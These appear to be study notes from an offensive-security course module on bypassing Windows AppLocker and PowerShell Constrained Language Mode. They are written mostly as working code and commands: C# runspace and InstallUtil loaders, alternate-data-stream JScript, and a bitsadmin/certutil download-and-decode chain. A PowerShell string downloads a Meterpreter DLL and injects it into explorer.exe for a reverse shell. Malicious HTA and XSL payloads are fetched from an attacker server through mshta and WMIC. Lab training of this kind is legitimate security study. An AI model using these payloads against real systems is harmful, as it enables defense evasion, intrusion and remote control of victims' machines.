Application Whitelisting — Full Module Explanation
1. What is Application Whitelisting and Why It Matters
Previous modules: AV bypass was relatively straightforward
This module:      Application whitelisting blocks EVERYTHING
                  except pre-approved applications
```
┌─────────────────────────────────────────────────────┐
│  Antivirus:  Blocks KNOWN bad things                │
│  Whitelisting: Blocks EVERYTHING except known good  │
│                                                     │
│  Impact:                                            │
│  → Blocks custom shellcode runners                  │
│  → Blocks reverse shells                            │
│  → Blocks privilege escalation tools                │
│  → Blocks even copied system executables            │
└─────────────────────────────────────────────────────┘
```
The solution is "Living off the Land" (LOLBAS/LOLBIN) — abusing trusted, already-whitelisted Windows applications to execute our code.

2. How Application Whitelisting Works (Theory)
Kernel-mode implementation (AppLocker)

```
New process created
      ↓
Windows kernel calls PsSetCreateProcessNotifyRoutineEx
      ↓
AppLocker's kernel driver (APPID.SYS) callback fires
      ↓
APPIDSVC service checks the application against ruleset
      ↓
  Allowed? → Process continues
  Blocked? → Process terminated + error message
```
Available solutions
```
SRP (Software Restriction Policies)
→ Pre-Windows 7, superseded, legacy

AppLocker
→ Windows 7+, still most common
→ Components: APPID.SYS (kernel) + APPIDSVC (user-mode service)
→ Available ONLY on Enterprise and Ultimate editions

WDAC (Windows Defender Application Control)
→ Formerly "Device Guard"
→ Enforced from the HyperVisor level (deeper than kernel)
→ Requires Windows 10 + specific hardware
→ Uses VBS (Virtualization-based Security) + HVCI
→ Rarely deployed due to complexity
```
3. AppLocker Setup and Rules
Three rule types
```
1. FILE PATH RULES
   → Whitelist by filename and path
   → Can be recursive (entire directory)
   → Example: Allow everything in C:\Windows\*

2. FILE HASH RULES
   → SHA256 Authenticode hash of a specific file
   → Allows one specific file regardless of location
   → Breaks when the file is updated

3. PUBLISHER RULES (Digital Signature)
   → Whitelist all files from a publisher
   → Example: All Microsoft-signed binaries
   → Survives version updates
```
Four file type categories
```
1. Executables (.exe)
2. Windows Installer files (.msi)
3. Scripts (.ps1, .js, .vbs, .cmd, .bat)
   → Does NOT include Python, Java, etc.
4. Packaged Apps (UWP/Microsoft Store apps)
```
Configuring AppLocker (GPO path)
```
Local Computer Policy
  → Computer Configuration
    → Windows Settings
      → Security Settings
        → Application Control Policies
          → AppLocker
```
Two enforcement modes:
```
Enforce rules  → Blocks execution, writes to event log
Audit only     → Allows execution but writes to event log
                 (useful for testing before enforcing)
```
Default rules (what gets created automatically)
```
Rule 1: Allow ALL USERS to run executables in:
        C:\Program Files\*
        C:\Program Files (x86)\*
        C:\Windows\*

Rule 2: Allow ADMINISTRATORS to run ANYTHING

Logic: Non-admin users can't write to those folders
       → safe to whitelist them
       → everything else is blocked
```
Activating rules
```bash
# After configuring in GPO editor, force apply:
gpupdate /force
```
Testing AppLocker
```bash
# Copy calc.exe outside whitelisted folders and try to run it
C:\Users\student> copy C:\Windows\System32\calc.exe calc2.exe
C:\Users\student> calc2.exe
This program is blocked by group policy.
For more information, contact your system administrator.
```
Event log location for violations:
```
Event Viewer →
  Applications and Services Logs →
    Microsoft →
      Windows →
        AppLocker →
          EXE and DLL
```
The event log entry shows exactly which file was blocked, what user tried to run it, and when.

4. Basic Bypass #1: Trusted Folders (Writable + Executable)
The logic
```
Default rules whitelist C:\Windows\* recursively
Assumption: non-admin users can't WRITE to C:\Windows\*
Reality:    Some subdirectories ARE writable by normal users
```
Finding writable folders with AccessChk (SysInternals)
```bash
# -w = writable, -u = suppress errors, -s = recurse subdirectories
C:\Tools\SysinternalsSuite> accesschk.exe "student" C:\Windows -wus

# Output (abbreviated):
RW C:\Windows\Tasks          ← WRITABLE
RW C:\Windows\Temp
RW C:\Windows\Tracing
RW C:\Windows\Registration\CRMLog
RW C:\Windows\System32\FxsTmp
 W C:\Windows\System32\Tasks
...
# 29 writable subdirectories found!
```
Verifying execute permissions with icacls
```
bash
C:\Tools\SysinternalsSuite> icacls.exe C:\Windows\Tasks

C:\Windows\Tasks NT AUTHORITY\Authenticated Users:(RX,WD)
                 BUILTIN\Administrators:(F)
                 ...

# RX = Read + Execute
# WD = Write Data (create files)
# → Authenticated Users have BOTH write AND execute
# → student user can write AND execute here
```
The bypass
```
bash
# Copy our payload to the whitelisted + writable folder
copy calc.exe C:\Windows\Tasks\calc.exe

# Run it — AppLocker allows it because C:\Windows\Tasks is whitelisted
C:\Windows\Tasks\calc.exe  ← WORKS!
```
Figure 6 shows: calc.exe running successfully from C:\Windows\Tasks, proving the bypass works.

5. Basic Bypass #2: DLL Whitelisting Gap
The problem
```
Default AppLocker rules do NOT protect DLLs
→ We can load ANY DLL even if .exe rules are enforced
```
Proof of concept DLL (C/C++)
```
cpp
#include "stdafx.h"
#include <Windows.h>
BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}

// Exported function that runs when called
extern "C" __declspec(dllexport) void run()
{
    MessageBoxA(NULL, "Execution happened", "Bypass", MB_OK);
}
```
Loading the DLL with rundll32 (native Windows tool)
```
bash
# rundll32 is in C:\Windows\System32 → whitelisted
# Syntax: rundll32 <path_to_dll>,<exported_function>
rundll32 C:\Tools\TestDll.dll,run
```
Figure 7 shows: A message box saying "Execution happened" — proving the DLL ran successfully despite AppLocker.

Enabling DLL rules (hardening)
```
GPO Editor → AppLocker → Properties → Advanced tab
→ Check "Enable the DLL rule collection"
→ Apply → back to Enforcement tab → enable DLL enforcement
→ gpupdate /force
```
Figure 8 shows: The DLL rule enforcement option in AppLocker properties.
Figure 9 shows: The error message when DLL rules block TestDll.dll.

Note: Even with DLL rules enabled, C:\Windows\Tasks is still writable and executable, so the same folder bypass works for DLLs too.

6. Bypass #3: Alternate Data Streams (ADS)
What are Alternate Data Streams
```
NTFS file system supports multiple "streams" per file:
  Primary stream:   The actual file content (what you normally see)
  Alternate stream: Hidden additional data attached to the file

Syntax: filename.ext:streamname

Example:
  logfile.log          ← primary stream (the log)
  logfile.log:test.js  ← alternate stream (hidden Jscript!)
```
The bypass concept
```
Find a file in a WHITELISTED folder that:
  1. Is WRITABLE by the student user
  2. Can be EXECUTED (the folder has execute permission)

Attach our malicious script as an ADS of that file
Execute the ADS directly
→ AppLocker sees the trusted folder path → allows it
```
The attack steps
Step 1: Create the malicious script
```
javascript
// test.js — saved in student's home directory
var shell = new ActiveXObject("WScript.Shell");
var res = shell.Run("cmd.exe");
```
Step 2: Find a writable file in a trusted location
```
TeamViewer 12 is installed on the victim machine
Its log file is at:
C:\Program Files (x86)\TeamViewer\TeamViewer12_Logfile.log

This file is:
✅ In a whitelisted folder (C:\Program Files (x86)\*)
✅ Writable by the student user
```
Step 3: Write the script to the ADS
```
bash
# type command reads test.js and writes it to the ADS
# : notation specifies the stream name
type test.js > "C:\Program Files (x86)\TeamViewer\TeamViewer12_Logfile.log:test.js"
```
Step 4: Verify the ADS exists
```
bash
# dir /r shows alternate data streams
dir /r "C:\Program Files (x86)\TeamViewer\TeamViewer12_Logfile.log"

# Output:
# 03/09/2020  08:34 AM   32,489  TeamViewer12_Logfile.log
#                             79  TeamViewer12_Logfile.log:test.js:$DATA
#                                 ↑ ADS is 79 bytes = our script
```
Step 5: Execute the ADS
```
bash
# wscript with the ADS path runs the hidden Jscript
wscript "C:\Program Files (x86)\TeamViewer\TeamViewer12_Logfile.log:test.js"
```
Figure 10 shows: A new command prompt opening — the Jscript executed successfully from the ADS, bypassing AppLocker.

7. Bypass #4: Third-Party Execution Engines
AppLocker's blind spots
```
AppLocker ONLY enforces rules for:
  .exe, .msi, .ps1, .js, .vbs, .cmd, .bat

AppLocker does NOT enforce against:
  Python scripts (.py)      → if Python is installed
  Java files (.jar)         → if JRE is installed
  VBA macros in Office docs → if document is outside whitelisted folder
  Any other scripting engine
```
Python bypass
```
bash
C:\Users\student> echo print("This executed") > test.py
C:\Users\student> python test.py
This executed   ← AppLocker did nothing
```
VBA macro bypass
```
If a Word document (.docm) is saved OUTSIDE a whitelisted folder:
→ AppLocker cannot restrict execution of its embedded macros
→ All our previous Word macro tradecraft still works!
→ This is why Office documents are so valuable for client-side attacks
8. PowerShell Constrained Language Mode (CLM)
What CLM is
When AppLocker (or WDAC) enforces PowerShell script rules:
→ PowerShell automatically enters Constrained Language Mode
```
Three language mode levels:
```
┌──────────────────────────────────────────────────┐
│ FullLanguage (default for admins)                │
│ → ALL cmdlets allowed                            │
│ → Entire .NET framework accessible               │
│ → C# code execution allowed                      │
│ → Reflection works                               │
├──────────────────────────────────────────────────┤
│ ConstrainedLanguage (CLM — for non-admin users)  │
│ → NO .NET framework calls                        │
│ → NO C# code execution                           │
│ → NO reflection                                  │
│ → Basic cmdlets still work                       │
├──────────────────────────────────────────────────┤
│ NoLanguage                                       │
│ → No script text at all                          │
└──────────────────────────────────────────────────┘
```
Detecting the current language mode

```
powershell
# Non-admin student user:
PS C:\Users\student> $ExecutionContext.SessionState.LanguageMode
ConstrainedLanguage

# Admin Offsec user:
PS C:\Windows\system32> $ExecutionContext.SessionState.LanguageMode
FullLanguage
```
What CLM blocks
```
powershell
# Trying to call a simple .NET method in CLM:
PS C:\Users\student> [Math]::Cos(1)
Cannot invoke method. Method invocation is supported only on core types
in this language mode.
    + FullyQualifiedErrorId : MethodInvocationNotSupportedInConstrainedLanguage

# This means ALL our previous tradecraft is broken:
# → No VirtualAlloc / CreateThread calls
# → No reflection-based AMSI bypasses
# → No shellcode runners
```
9. CLM Bypass #1: Custom Runspaces
The key insight
```
PowerShell.exe  →  just a UI wrapper
Real engine     →  System.Management.Automation.dll

We can create a C# application that:
1. Creates a custom PowerShell runspace
2. Runs arbitrary PowerShell inside it
3. The runspace is NOT restricted by AppLocker CLM
4. Even if PowerShell.exe is blocked, this still works
```
Complete C# code
```
csharp
using System;
using System.Management.Automation;
using System.Management.Automation.Runspaces;

namespace Bypass
{
    class Program
    {
        static void Main(string[] args)
        {
            // Step 1: Create a custom runspace
            Runspace rs = RunspaceFactory.CreateRunspace();
            rs.Open();

            // Step 2: Create a PowerShell instance and assign the runspace
            PowerShell ps = PowerShell.Create();
            ps.Runspace = rs;

            // Step 3: Add and execute our PowerShell script
            // This writes the language mode to a file so we can verify
            String cmd = "$ExecutionContext.SessionState.LanguageMode | " +
                         "Out-File -FilePath C:\\Tools\\test.txt";
            ps.AddScript(cmd);
            ps.Invoke();

            // Step 4: Cleanup
            rs.Close();
        }
    }
}
```
Important: Need to add System.Management.Automation.dll as a reference manually:
```
Right-click References → Add Reference → Browse →
C:\Windows\assembly\GAC_MSIL\System.Management.Automation\
1.0.0.0__31bf3856ad364e35\System.Management.Automation.dll
```
Testing the bypass
```
bash
# From student's home directory → blocked
C:\Users\student> Bypass.exe
This program is blocked by group policy.

# Copy to whitelisted folder and run
C:\Users\student> copy Bypass.exe C:\Windows\Tasks
C:\Users\student> C:\Windows\Tasks\Bypass.exe

# Check the output
C:\Users\student> type C:\Tools\test.txt
FullLanguage        ← CLM bypassed! Running as FullLanguage
```
Expanded use case: Running PowerUp for privilege escalation
```
csharp
// Host PowerUp.ps1 on Kali's Apache server
// Modify the cmd variable to download and execute it:
String cmd = "(New-Object System.Net.WebClient).DownloadString(" +
             "'http://192.168.119.120/PowerUp.ps1') | IEX; " +
             "Invoke-AllChecks | Out-File -FilePath C:\\Tools\\test.txt";
```
```
bash
# Execute and check results
C:\Users\student> C:\Windows\Tasks\Bypass.exe
C:\Users\student> type C:\Tools\test.txt

[*] Running Invoke-AllChecks
[*] Checking if user is in a local group with administrative privileges...
[*] Checking for unquoted service paths...
...   ← Full PowerUp output
```
10. CLM Bypass #2: InstallUtil
The problem with custom runspaces
```
The C# executable still needs to be in a whitelisted folder
OR we need another way to execute it
```
What InstallUtil is
```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\installutil.exe

→ Native .NET tool for installing/uninstalling server resources
→ Located in C:\Windows\* → WHITELISTED by default
→ Can execute C# code inside its Installer class methods
→ Does NOT require admin for the Uninstall method
```
How to abuse it
```
InstallUtil calls the Uninstall method of the Installer class
We put our malicious code INSIDE the Uninstall method
InstallUtil is whitelisted → our code runs
```
C# code structure for InstallUtil
```
csharp
using System;
using System.Management.Automation;
using System.Management.Automation.Runspaces;
using System.Configuration.Install;  // ← requires assembly reference

namespace Bypass
{
    class Program
    {
        // Main method is a decoy — not what gets executed by InstallUtil
        static void Main(string[] args)
        {
            Console.WriteLine("This is the main method which is a decoy");
        }
    }

    // This attribute tells InstallUtil this class is an installer
    [System.ComponentModel.RunInstaller(true)]
    public class Sample : System.Configuration.Install.Installer
    {
        // This is what InstallUtil executes with /U flag
        public override void Uninstall(System.Collections.IDictionary savedState)
        {
            // Our custom runspace code runs HERE — bypasses CLM
            String cmd = "$ExecutionContext.SessionState.LanguageMode | " +
                         "Out-File -FilePath C:\\Tools\\test.txt";

            Runspace rs = RunspaceFactory.CreateRunspace();
            rs.Open();

            PowerShell ps = PowerShell.Create();
            ps.Runspace = rs;
            ps.AddScript(cmd);
            ps.Invoke();

            rs.Close();
        }
    }
}
```
Add assembly reference for System.Configuration.Install:
```
References → Add Reference → Assemblies →
Scroll to System.Configuration.Install → check it → OK
```
Executing via InstallUtil
```
bash
# Running Bypass.exe directly as student → BLOCKED
C:\Users\student> C:\Tools\Bypass.exe
This program is blocked by group policy.

# Using InstallUtil to execute it → ALLOWED
C:\Users\student> C:\Windows\Microsoft.NET\Framework64\v4.0.30319\installutil.exe `
    /logfile= /LogToConsole=false /U C:\Tools\Bypass.exe

Microsoft (R) .NET Framework Installation utility Version 4.8.3752.0
Copyright (C) Microsoft Corporation.  All rights reserved.

# Check the output
C:\Users\student> type C:\Tools\test.txt
FullLanguage    ← CLM bypassed through InstallUtil!

# Flags explained:
# /logfile=      → no log file created
# /LogToConsole=false → suppress output
# /U             → triggers Uninstall method (doesn't need admin)
```

11. Living Off the Land: Download + Decode + Execute Chain
The problem
```
InstallUtil requires the .exe file to be on disk
Writing a .exe to disk → antivirus might detect it
```
Solution: Encode it, download it, decode it, execute it
Step-by-step "Living off the Land" chain
On the development machine (Offsec user):
```
bash
# Base64-encode the compiled executable with certutil
certutil -encode C:\Users\Offsec\source\repos\Bypass\bin\x64\Release\Bypass.exe file.txt

# Output:
# Input Length = 5120
# Output Length = 7098
# CertUtil: -encode command completed successfully.

# file.txt now contains:
# -----BEGIN CERTIFICATE-----
# TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAA...
# (Base64 encoded executable)
```
Copy file.txt to Kali's Apache web server
```
bash
# file.txt is now at http://192.168.119.120/file.txt
On the victim machine (student user):
```
```
bash
# Step 1: Download with bitsadmin (native Windows tool)
bitsadmin /Transfer myJob http://192.168.119.120/file.txt C:\Users\student\enc.txt
# Output: Transfer complete.

# Step 2: Decode with certutil
certutil -decode enc.txt Bypass.exe
# Output: CertUtil: -decode command completed successfully.

# Step 3: Execute with InstallUtil
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\installutil.exe `
    /logfile= /LogToConsole=false /U C:\users\student\Bypass.exe
```
All in one command
```
bash
bitsadmin /Transfer myJob http://192.168.119.120/file.txt C:\users\student\enc.txt && `
certutil -decode C:\users\student\enc.txt C:\users\student\Bypass.exe && `
del C:\users\student\enc.txt && `
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\installutil.exe `
    /logfile= /LogToConsole=false /U C:\users\student\Bypass.exe
```
Why this works:
```
bitsadmin   → whitelisted native tool for downloads
certutil    → whitelisted native tool for encode/decode
installutil → whitelisted native .NET tool
→ Zero custom executables run from non-whitelisted locations
→ The payload is Base64 encoded → may evade AV on download
```

12. Reviving Reflective DLL Injection Through InstallUtil
Combining everything for a reverse shell
```
csharp
// Modify the cmd variable in the custom runspace to:
String cmd = 
    // Download Meterpreter DLL as byte array (never touches disk)
    "$bytes = (New-Object System.Net.WebClient).DownloadData(" +
    "'http://192.168.119.120/met.dll');" +
    
    // Download and execute the reflective PE injection script
    "(New-Object System.Net.WebClient).DownloadString(" +
    "'http://192.168.119.120/Invoke-ReflectivePEInjection.ps1') | IEX;" +
    
    // Get explorer.exe PID and inject
    "$procid = (Get-Process -Name explorer).Id;" +
    "Invoke-ReflectivePEInjection -PEBytes $bytes -ProcId $procid";
```
Result:
```
InstallUtil → executes our C# → creates custom runspace
→ FullLanguage PowerShell runs freely
→ Downloads Meterpreter DLL to memory
→ Reflectively injects into explorer.exe
→ Reverse shell established
→ DLL never touches disk
→ AppLocker DLL rules bypassed (DLL loaded from memory)
→ CLM bypassed (custom runspace)
→ AMSI can be bypassed in the same PowerShell script
```
13. Advanced Bypass: Microsoft.Workflow.Compiler.exe
The goal
```
Find a native, signed, whitelisted Microsoft binary
that will compile and execute arbitrary C# code
→ 100% "living off the land"
→ No custom executables needed
```
Discovery process (reverse engineering with dnSpy)

dnSpy is a .NET decompiler that shows the actual C# source code from compiled assemblies.

Target assembly
```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\System.Workflow.ComponentModel.dll
→ Located in a whitelisted path
→ Signed by Microsoft → whitelisted by publisher rule
```
Following the code path in dnSpy

Step 1: Open System.Workflow.ComponentModel.dll in dnSpy

Figure 12 shows: dnSpy interface with the decompiled assembly in the Assembly Explorer panel, showing all namespaces, classes, and methods.

Step 2: Navigate to the interesting namespace
```
System.Workflow.ComponentModel.Compiler namespace
→ WorkflowCompiler class
  → Compile method  ← start here
```
Step 3: Follow Compile → WorkflowCompilerInternal.Compile → GenerateLocalAssembly

Eventually reaching:
```
csharp
// Line 291 in GenerateLocalAssembly:
CompilerResults compilerResults = codeDomProvider.CompileAssemblyFromFile(
    compilerParameters, 
    (string[])arrayList3.ToArray(typeof(string))
);
// ↑ This COMPILES our C# file!
```
Step 4: Follow into the compilation chain
```
CompileAssemblyFromFile 
  → CompileAssemblyFromFileBatch (interface)
    → Implementation: FromFileBatch
      → Compile (actually compiles the C# to assembly)
```
Step 5: Find the Assembly.Load call
```
csharp
// Line 377 in FromFileBatch:
if (!FileIntegrity.IsEnabled)
{
    compilerResults.CompiledAssembly = Assembly.Load(array, null, options.Evidence);
    return compilerResults;
}
// FileIntegrity.IsEnabled = true ONLY if WDAC is active
// With only AppLocker → FileIntegrity.IsEnabled = FALSE
// → Assembly.Load ALWAYS executes → our compiled code is loaded!
```
Step 6: Find where code EXECUTES

Figure 13 shows: dnSpy's Analyze panel showing which methods call CompileAssemblyFromFileBatch.
```
csharp
// In InternalCompileFromDomBatch:
// Line 52-111:
foreach (Type type in typeProvider.LocalAssembly.GetTypes())
{
    // Check if the class inherits from Activity AND is not abstract
    if (TypeProvider.IsAssignable(typeof(Activity), type) && !type.IsAbstract)
    {
        // ...
        // Line 111: INSTANTIATES the class → calls the CONSTRUCTOR
        activity = (Activator.CreateInstance(type) as Activity);
    }
}
// Constructor code = our malicious code = EXECUTION!
```
Step 7: Find the executable that calls Compile

Figure 14 shows: dnSpy's Analyze panel for the Compile method showing "Used By" section.

Figure 15 shows: Microsoft.Workflow.Compiler application in the Assembly Explorer, with the Compile method call visible in Main.
```
csharp
// Main method of Microsoft.Workflow.Compiler.exe:
private static void Main(string[] args)
{
    if (args == null || args.Length != 2)
    {
        throw new ArgumentException("Invalid arguments");
    }
    CompilerInput compilerInput = Program.ReadCompilerInput(args[0]);
    WorkflowCompilerResults results = new WorkflowCompiler().Compile(
        compilerInput.Parameters, 
        compilerInput.Files
    );
    Program.WriteCompilerOutput(args[1], results);
}
// Two arguments:
// args[0] = XML file with compiler params and C# file path
// args[1] = output file (compiler results, we don't care about this)
Creating the required XML input file
Using SerializeInputToWrapper (discovered in dnSpy)
```
Figure 16 shows: dnSpy showing that DataContractSerializer is used in both ReadCompilerInput and SerializeInputToWrapper — the latter being the serialization counterpart we can use.
```
powershell
# PowerShell script to generate the correctly-formatted XML
# (run as admin/Offsec to avoid AppLocker)
```
# Step 1: Load Microsoft.Workflow.Compiler.exe as an assembly
```
$workflowexe = "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe"
$workflowasm = [Reflection.Assembly]::LoadFrom($workflowexe)
```
# Step 2: Get the private SerializeInputToWrapper method via reflection

```
$SerializeInputToWrapper = [Microsoft.Workflow.Compiler.CompilerWrapper].GetMethod(
    'SerializeInputToWrapper', 
    [Reflection.BindingFlags] 'NonPublic, Static'
)
```
# Step 3: Load the System.Workflow.ComponentModel.dll
```
Add-Type -Path 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\System.Workflow.ComponentModel.dll'
```
# Step 4: Create compiler parameters

```
$compilerparam = New-Object -TypeName Workflow.ComponentModel.Compiler.WorkflowCompilerParameters
$compilerparam.GenerateInMemory = $True  # ← Critical! Must be true
```
# Step 5: Invoke the serialization method
```
$pathvar = "test.txt"  # ← will be replaced with our C# file path
$output = "C:\Tools\run.xml"
$tmp = $SerializeInputToWrapper.Invoke(
    $null, 
    @([Workflow.ComponentModel.Compiler.WorkflowCompilerParameters] $compilerparam, 
      [String[]] @(,$pathvar))
)
Move-Item $tmp $output
```
# Step 6: Grant student user access to the XML file
```
$Acl = Get-ACL $output
$AccessRule = New-Object System.Security.AccessControl.FileSystemAccessRule(
    "student","FullControl","none","none","Allow"
)
$Acl.AddAccessRule($AccessRule)
Set-Acl $output $Acl
```
What the generated XML looks like:
```
xml
<?xml version="1.0" encoding="utf-8"?>
<CompilerInput xmlns:i="..." xmlns="...">
  <files xmlns:d2p1="...">
    <d2p1:string>test.txt</d2p1:string>  ← our C# file path goes here
  </files>
  <parameters xmlns:d2p1="...">
    <!-- GenerateInMemory = true (critical) -->
    <!-- OutputAssembly, TempFiles, etc. -->
    ...
  </parameters>
</CompilerInput>
```
Writing the malicious C# code
```
csharp
// test.txt — our C# code that will be compiled and executed
using System;
using System.Workflow.ComponentModel;  // ← required for Activity

// MUST inherit from Activity AND be non-abstract
// Constructor is called by CreateInstance → our code runs
public class Run : Activity
{
    public Run()
    {
        // THIS IS WHAT EXECUTES
        Console.WriteLine("I executed!");
        // Replace this with shellcode runner, process injection, etc.
    }
}
```
Executing the bypass
```
bash
# Two arguments:
# 1st: our XML file with compiler params + C# file path
# 2nd: output XML file (compiler results — we don't care)
C:\Tools> C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe `
    run.xml results.xml
```
```
I executed!    ← Our C# code ran through a whitelisted Microsoft binary!
Why this works
Microsoft.Workflow.Compiler.exe:
  → Located in C:\Windows\Microsoft.NET\Framework64\v4.0.30319\
  → Whitelisted by PATH rule (C:\Windows\*)
  → Signed by Microsoft → whitelisted by PUBLISHER rule
  → Compiles and executes our C# code
  → AppLocker never sees our C# code as a process
  → 100% "living off the land"
```
14. JScript Bypass #1: MSHTA
What MSHTA is
```
mshta.exe = Microsoft HTML Application host
Location:   C:\Windows\System32\mshta.exe  → WHITELISTED
Executes:   .hta files = HTML + embedded JScript/VBScript

Normally used for: Legitimate Windows applications
We use it for:     Executing our JScript despite AppLocker
```
Proof of concept HTA file
```
html
<html> 
<head> 
<script language="JScript">
    // This runs when mshta loads the file
    var shell = new ActiveXObject("WScript.Shell");
    var res = shell.Run("cmd.exe");
</script>
</head> 
<body>
<script language="JScript">
    // This closes the mshta window
    self.close();
</script>
</body> 
</html>
```
Figure 17 shows: A new command prompt opened by mshta.exe — AppLocker is bypassed.

Delivery via shortcut file
Create a Windows shortcut (.lnk) file with target:
`C:\Windows\System32\mshta.exe http://192.168.119.120/test.hta`
```
→ User double-clicks the shortcut
→ mshta.exe downloads and executes the .hta from our server
→ Our JScript runs
→ AppLocker doesn't block it (mshta.exe is whitelisted)
```
Figure 18 shows: The shortcut creation dialog with mshta.exe and the URL as the target path.

Weaponization
```
Embed DotNetToJscript shellcode runner inside the .hta file
→ User gets a shortcut file (small, looks innocent)
→ Double-click → mshta.exe fetches the .hta
→ JScript shellcode runner executes
→ Reverse shell established
→ All through a whitelisted Microsoft binary
15. JScript Bypass #2: XSL Transform (WMIC)
What XSL Transform is
XSL = Extensible Stylesheet Language
Used to: Transform XML documents to different formats (XHTML, text, etc.)
Allows:  Embedding JScript code that runs during transformation
```
Attack (Squiblytwo):
```
→ Craft a malicious .xsl file with embedded JScript
→ Trigger the transform using WMIC (Windows Management Instrumentation CLI)
→ WMIC is whitelisted → JScript runs → AppLocker bypassed
Malicious XSL file
xml
<?xml version='1.0'?>
<stylesheet version="1.0"
    xmlns="http://www.w3.org/1999/XSL/Transform"
    xmlns:ms="urn:schemas-microsoft-com:xslt"
    xmlns:user="http://mycompany.com/mynamespace">

    <output method="text"/>

    <!-- JScript code embedded in the XSL transform -->
    <ms:script implements-prefix="user" language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell");
            r.Run("cmd.exe");
        ]]>
    </ms:script>

</stylesheet>
```
Triggering the transform with WMIC
```
bash
# WMIC is in C:\Windows\System32\wbem\wmic.exe → WHITELISTED
# /format: downloads and applies the XSL transform
# The JScript inside the XSL runs during transformation

wmic process get brief /format:"http://192.168.119.120/test.xsl"
```
Figure 19 shows: A new command prompt opened by the XSL transform via WMIC — AppLocker bypassed.

Weaponization

Replace cmd.exe with DotNetToJscript shellcode runner:
```
→ Craft XSL file with our JScript payload
→ Host on Kali Apache server
→ Victim triggers it via a shortcut that runs:
   wmic process get brief /format:"http://attacker/payload.xsl"
→ Reverse shell established
→ No custom executables used
→ WMIC is whitelisted → no AppLocker violation
```
Full Bypass Summary Table

<img width="983" height="670" alt="image" src="https://github.com/user-attachments/assets/3303b9ee-3e71-47cf-a74f-001ac580d045" />

Golden Rules of This Module
```
1. Default AppLocker rules leave C:\Windows\Tasks writable AND executable
2. DLL rules are OFF by default — always try loading a DLL first
3. ADS can hide scripts inside trusted files in trusted locations
4. VBA macros in Office docs bypass AppLocker regardless of location
5. Custom runspaces bypass CLM — PowerShell.exe is not needed
6. InstallUtil executes C# code without admin rights via /U flag
7. Base64 encode + bitsadmin + certutil = stealth file download/decode
8. Microsoft.Workflow.Compiler compiles and runs arbitrary C# natively
9. mshta.exe executes JScript from .hta files — it's whitelisted
10. WMIC triggers XSL transforms that can embed JScript payloads
11. "Living off the land" = use trusted Microsoft tools for everything
12. The more native tools you use, the harder detection becomes
```




